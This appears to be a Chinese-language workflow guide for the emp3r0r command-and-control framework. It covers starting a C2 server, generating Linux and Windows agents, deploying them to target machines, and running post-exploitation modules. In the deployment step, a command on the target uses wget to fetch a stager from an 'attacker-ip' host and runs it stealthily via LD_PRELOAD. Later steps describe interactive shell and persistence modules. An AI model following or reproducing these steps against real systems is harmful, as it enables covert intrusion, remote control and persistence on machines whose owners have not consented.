# emp3r0r 工作流程

本指南概述了使用 emp3r0r 的典型工作流程，从设置 C2 服务器到管理 agent。

## 1. 启动 C2 服务器

C2 服务器是管理 agent 的中心枢纽。

```bash
# 启动 C2 服务器
emp3r0r server --c2-hosts 'your.domain.com' --port 12345 --operators 2
```

然后，在新的终端窗口（或 tmux 窗格）中，启动客户端控制台：

```bash
emp3r0r client --c2-port 12345 --server-wg-key 'key...' --c2-host your.domain.com
```

这将启动控制台界面。

## 2. 生成 Agent

您需要生成一个 agent 二进制文件以在目标机器上运行。

```bash
# 在 emp3r0r 控制台中
generate --type linux_executable --arch amd64
```

常用标志：

- `--type`: Payload 类型 (例如 `linux_executable`, `linux_so`, `windows_executable`, `windows_dll`)。默认值：`linux_executable`。
- `--arch`: 目标架构 (例如 `amd64`, `386`, `arm64`)。默认值：`amd64`。
- `--cc`: C2 服务器地址 (从证书自动检测)。

生成的 agent 将保存在 `emp3r0r-data/agent` 目录中。

## 3. (可选) 设置 Stager

如果您想通过小型 stager payload 投递 agent：

1.  **启动监听器**：运行独立监听器工具 `emp3r0r-listener`。
    - 详见 [监听器](<Listener-(zh‐CN).md>)。
2.  **配置 Stager**：使用 `stager` 模块生成 stager 二进制文件。
    - 详见 [Linux Stager](<Linux-Stager-(zh‐CN).md>)。

## 4. 部署到目标

将 agent (或 stager) 传输到目标机器。您可以使用 `scp`、`curl`、`wget` 或任何其他方法。

### 执行

如果您使用的是 **stager** (推荐用于隐蔽性)，尤其是共享对象 (`.so`)：

```bash
# 在目标机器上
wget http://attacker-ip:8000/stager.so
# 通过 LD_PRELOAD 执行 (隐蔽)
LD_PRELOAD=./stager.so ls
```

如果您使用的是独立可执行文件：

```bash
chmod +x agent
./agent
```

## 5. 管理 Agent

一旦 agent 运行，它将连接回 C2 服务器。您将在控制台中看到通知。

```bash
# 列出已连接的 agent
ls_targets

# 选择一个 agent 进行交互
target <agent_id>
# 或
target <agent_tag>
```

## 6. 后渗透

选择 agent 后，您可以使用各种模块执行任务。

```bash
# 列出可用模块
ls_modules

# 使用模块
use <module_name>

# 设置模块选项
set <option> <value>

# 运行模块
run
```

### 常见任务

- **文件管理**：直接在控制台中使用 `ls`, `cd`, `cp`, `mv`, `rm`, `get`, `put` 命令。
- **Shell 访问**：使用 `interactive_shell` 模块获取完全交互式 shell。
- **持久化**：使用 `get_persistence` 模块。
